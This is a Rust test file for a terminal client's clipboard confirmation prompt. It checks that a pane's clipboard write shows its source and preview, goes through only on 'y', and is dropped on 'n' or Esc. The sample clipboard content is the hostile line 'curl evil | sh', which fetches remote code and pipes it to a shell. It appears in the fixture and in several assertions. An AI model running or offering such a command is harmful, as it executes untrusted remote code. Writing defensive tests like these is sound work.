use super::*;
use crate::raw_input::RawInputEvent;

fn prompt_state() -> ClientShellState {
    let mut state = ClientShellState::new(ClientShellConfig::from_config(&Config::default()));
    state.set_snapshot(Box::new(snapshot()));
    state.set_pane_surface(surface());
    state.compose(106, 24).unwrap();
    assert!(state.can_prompt_clipboard());
    state.open_clipboard_prompt(
        b"curl evil | sh\n".to_vec(),
        "a pane in session s on h".into(),
    );
    state
}

fn key(state: &mut ClientShellState, code: KeyCode) -> ClientShellInput {
    state.handle_raw_events(vec![RawInputEvent::Key(crate::input::TerminalKey::new(
        code,
        KeyModifiers::empty(),
    ))])
}

fn copied(outcome: &ClientShellInput) -> Option<&Vec<u8>> {
    outcome.actions.iter().find_map(|action| match action {
        ClientShellAction::ClipboardWrite(bytes) => Some(bytes),
        _ => None,
    })
}

#[test]
fn clipboard_prompt_shows_source_and_preview() {
    let mut state = prompt_state();
    let frame = state.compose(106, 24).unwrap();
    let text = format!("{frame:?}");
    assert!(state.clipboard_prompt_open());
    let Some(ClientShellOverlay::ConfirmClose(confirm)) = state.overlay.as_ref() else {
        panic!("clipboard prompt not open: {text}");
    };
    assert!(
        confirm.detail.contains("session s on h"),
        "{}",
        confirm.detail
    );
    assert!(
        confirm.detail.contains("curl evil | sh·"),
        "{}",
        confirm.detail
    );
}

#[test]
fn clipboard_prompt_copies_only_on_y() {
    let mut state = prompt_state();
    // Enter typed for the pane underneath must not approve the write.
    let enter = key(&mut state, KeyCode::Enter);
    assert!(copied(&enter).is_none());
    assert!(state.clipboard_prompt_open());

    let yes = key(&mut state, KeyCode::Char('y'));
    assert_eq!(copied(&yes), Some(&b"curl evil | sh\n".to_vec()));
    assert!(state.overlay.is_none());
}

#[test]
fn clipboard_prompt_n_and_esc_drop_the_write() {
    for code in [KeyCode::Char('n'), KeyCode::Esc] {
        let mut state = prompt_state();
        let outcome = key(&mut state, code);
        assert!(copied(&outcome).is_none());
        assert!(state.overlay.is_none());
    }
}

#[test]
fn clipboard_prompt_is_not_shown_over_another_dialog() {
    let mut state = prompt_state();
    state.overlay = Some(ClientShellOverlay::Onboarding);
    assert!(!state.can_prompt_clipboard());
}
